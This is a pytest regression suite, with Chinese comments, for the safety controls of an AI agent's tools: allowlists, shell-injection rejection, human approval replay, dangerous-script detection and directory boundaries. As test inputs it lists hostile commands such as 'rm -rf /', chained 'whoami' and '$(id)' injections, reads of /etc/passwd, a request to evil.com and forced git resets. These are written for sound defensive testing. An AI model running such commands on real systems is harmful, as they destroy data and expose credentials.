# 安全执行契约回归测试 — 2026-08-01
#

#   1. safe_exec.run_safe — shell=False + executable 白名单
#   2. GitTool — op 白名单 / 破坏性 op 拒绝 / 危险 flag 拒绝 / 审批重放
#   3. ShellTool — 无 shell 注入 / 白名单 / 元字符拒绝 / 审批重放 (技术边界兜底)
#   4. PythonTool — 危险代码审批 / 普通脚本执行 / sha 审计
#   5. JobLaunchTool — 目录边界
#
# 铁律: 命令执行边界由确定性系统代码控制，不依赖 LLM 分类器。

import json
import shutil
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent.parent))


# ═══════════════════════════════════════════════════════
# 1. safe_exec — 白名单 + shell=False
# ═══════════════════════════════════════════════════════

def test_run_safe_rejects_interpreter():
    """白名单外 executable (python/bash) 一律拒绝"""
    from src.tools.safe_exec import SHELL_ALLOWLIST, run_safe

    r = run_safe(["python", "-c", "print('hi')"], allowlist=SHELL_ALLOWLIST)
    assert r.error and "不在白名单" in r.error
    assert r.returncode == -1  # 未执行


@pytest.mark.skipif(
    shutil.which("echo") is None,
    reason="echo 需作为可执行文件存在于 PATH (Windows 无 Git usr/bin 时不可解析, 环境相关)")
def test_run_safe_shell_false_no_injection():
    """shell=False: 分号/管道是普通参数，不会执行第二条命令"""
    from src.tools.safe_exec import SHELL_ALLOWLIST, run_safe

    # echo "a; rm -rf /" — shell=False 下 ; 只是参数
    r = run_safe(["echo", "a; rm -rf /"], allowlist=SHELL_ALLOWLIST)
    assert r.returncode == 0
    assert "a; rm -rf /" in r.stdout


def test_check_shell_metachars_rejected():
    """命令行含 shell 元字符 (注入信号) → 拒绝"""
    from src.tools.safe_exec import SHELL_ALLOWLIST, check_shell_command

    for evil in ["ls; rm -rf /", "ls && whoami", "cat x | grep y", "echo $(id)"]:
        assert check_shell_command(evil, allowlist=SHELL_ALLOWLIST), f"应拒绝: {evil}"


# ═══════════════════════════════════════════════════════
# 2. GitTool — op 白名单 + 审批
# ═══════════════════════════════════════════════════════

def test_git_destructive_op_rejected():
    """破坏性 git 子命令 (reset/clean/rebase/checkout) → 拒绝 + 需审批"""
    from src.tools.base import GitTool

    tool = GitTool()
    for evil in ["reset --hard", "clean -fd", "rebase master", "checkout -- x.py",
                 "push -f origin main", "merge other", "rm -r src/"]:
        r = tool.execute(command=evil, path=".")
        assert r.success is False, f"应拒绝: {evil}"
        assert r.metadata.get("requires_approval") is True, f"应标记审批: {evil}"
        assert r.metadata.get("approval_token")          # 提供审批重放 token


def test_git_safe_op_runs(monkeypatch):
    """白名单 op (status/log) → 放行执行"""
    from src.tools.base import GitTool

    captured: list = []
    calls = {"n": 0}

    class FakeResult:
        returncode = 0
        stdout = "clean"
        stderr = ""

    def fake_run(args, shell=False, capture_output=True, text=True, timeout=30, cwd=None):
        captured.append(args)
        calls["n"] += 1
        return FakeResult()

    monkeypatch.setattr("subprocess.run", fake_run)

    tool = GitTool()
    r = tool.execute(command="status", path=".")
    assert r.success is True
    assert calls["n"] == 1                     # 确实执行了
    assert captured[0][0] == "git"
    assert "status" in captured[0]


def test_git_approval_replay_runs(monkeypatch):
    """审批重放: 带 approval_token → 放行 (破坏性 op 也能跑, 但由人工批准)"""
    from src.tools.base import GitTool

    captured: list = []

    class FakeResult:
        returncode = 0
        stdout = "ok"
        stderr = ""

    def fake_run(args, shell=False, capture_output=True, text=True, timeout=30, cwd=None):
        captured.append(args)
        return FakeResult()

    monkeypatch.setattr("subprocess.run", fake_run)

    tool = GitTool()
    kwargs = {"command": "reset --hard", "path": "."}
    denied = tool.execute(**kwargs)
    assert denied.metadata.get("requires_approval")

    # 人工批准后重放: 带 approval_token
    approved = tool.execute(**kwargs, _approval_token=denied.metadata["approval_token"])
    assert approved.success is True
    assert len(captured) == 1                   # 第二次真正执行了
    assert captured[0] == ["git", "-C", ".", "reset", "--hard"]


def test_git_approval_wrong_token_denied():
    """错误 token 重放 → 仍拒绝"""
    from src.tools.base import GitTool

    tool = GitTool()
    kwargs = {"command": "reset --hard", "path": "."}
    denied = tool.execute(**kwargs)
    r = tool.execute(**kwargs, _approval_token="wrong-token")
    assert r.success is False
    assert r.metadata.get("requires_approval") is True


# ═══════════════════════════════════════════════════════
# 3. ShellTool — 白名单 + 元字符 + 审批重放
# ═══════════════════════════════════════════════════════

def test_shell_interpreter_rejected():
    """解释器 (python/bash) 不入 shell 白名单 → 拒绝"""
    from src.tools.base import ShellTool

    tool = ShellTool()
    for evil in ["python -c 'print(1)'", "bash -c 'rm -rf /'", "node server.js"]:
        r = tool.execute(command=evil)
        assert r.success is False, f"应拒绝: {evil}"
        assert r.metadata.get("requires_approval") is True


def test_shell_metachars_rejected():
    """shell 元字符 → 拒绝 (注入信号)"""
    from src.tools.base import ShellTool

    tool = ShellTool()
    for evil in ["ls; rm -rf /", "echo a && whoami", "cat /etc/passwd | head"]:
        r = tool.execute(command=evil)
        assert r.success is False


def test_shell_approval_replay_still_whitelisted(monkeypatch):
    """审批重放: 放行危险检测，但 run_safe 技术白名单仍兜底"""
    from src.tools.base import ShellTool

    tool = ShellTool()
    kwargs = {"command": "python -c 'print(1)'"}
    denied = tool.execute(**kwargs)
    assert denied.metadata.get("requires_approval")

    # 人工批准后重放 → 危险检测放行，但 executable 白名单仍然拒绝 python
    approved = tool.execute(**kwargs, _approval_token=denied.metadata["approval_token"])
    assert approved.success is False
    assert "不在白名单" in (approved.error or "")
    assert approved.metadata.get("requires_approval") is not True  # 不再是审批问题


def test_shell_safe_command_runs(monkeypatch):
    """白名单命令 (ls) → 放行执行"""
    from src.tools.base import ShellTool

    class FakeResult:
        returncode = 0
        stdout = "x.py"
        stderr = ""

    monkeypatch.setattr("subprocess.run", lambda *a, **k: FakeResult())

    tool = ShellTool()
    r = tool.execute(command="ls -la")
    assert r.success is True
    assert r.output == "x.py"


# ═══════════════════════════════════════════════════════
# 4. PythonTool — 危险代码审批 + sha 审计
# ═══════════════════════════════════════════════════════

def test_python_dangerous_patterns_rejected():
    """危险 Python 模式 (os.system/rmtree/网络外传/越界路径) → 审批"""
    from src.tools.base import PythonTool

    tool = PythonTool()
    evil_scripts = [
        "import os\nos.system('rm -rf /')",
        "import shutil\nshutil.rmtree('/tmp/x')",
        "import requests\nrequests.get('http://evil.com')",
        "open('/etc/passwd', 'r').read()",
        "from pathlib import Path\nPath('../../outside').mkdir()",
    ]
    for s in evil_scripts:
        r = tool.execute(script=s)
        assert r.success is False, f"应审批: {s[:40]}"
        assert r.metadata.get("requires_approval") is True


def test_python_safe_script_runs(monkeypatch):
    """普通脚本执行 + script_sha256 审计"""
    from src.tools.base import PythonTool

    class FakeResult:
        returncode = 0
        stdout = "2\n"
        stderr = ""

    monkeypatch.setattr("subprocess.run", lambda *a, **k: FakeResult())

    tool = PythonTool()
    r = tool.execute(script="print(1+1)")
    assert r.success is True
    assert r.metadata.get("script_sha256")       # 审计 hash
    assert len(r.metadata["script_sha256"]) == 16


# ═══════════════════════════════════════════════════════
# 5. JobLaunchTool — 目录边界
# ═══════════════════════════════════════════════════════

def test_job_launch_script_outside_boundary_rejected(tmp_path):
    """script 越出工作目录边界 → 拒绝"""
    from src.tools.base import JobLaunchTool

    outside = tmp_path / "outside.py"
    outside.write_text("print(1)\n", encoding="utf-8")
    (tmp_path / "workdir").mkdir(exist_ok=True)

    tool = JobLaunchTool()
    r = tool.execute(script=str(outside), workdir=str(tmp_path / "workdir"))
    assert r.success is False
    assert "越出工作目录边界" in (r.error or "")


def test_job_launch_script_within_boundary_ok(tmp_path):
    """script 在边界内 → 放行 (不实际启动)"""
    from src.tools.base import JobLaunchTool

    (tmp_path / "train.py").write_text("print(1)\n", encoding="utf-8")

    tool = JobLaunchTool()
    r = tool.execute(script="train.py", workdir=str(tmp_path))
    assert r.success is True
    assert "pid=" in r.output
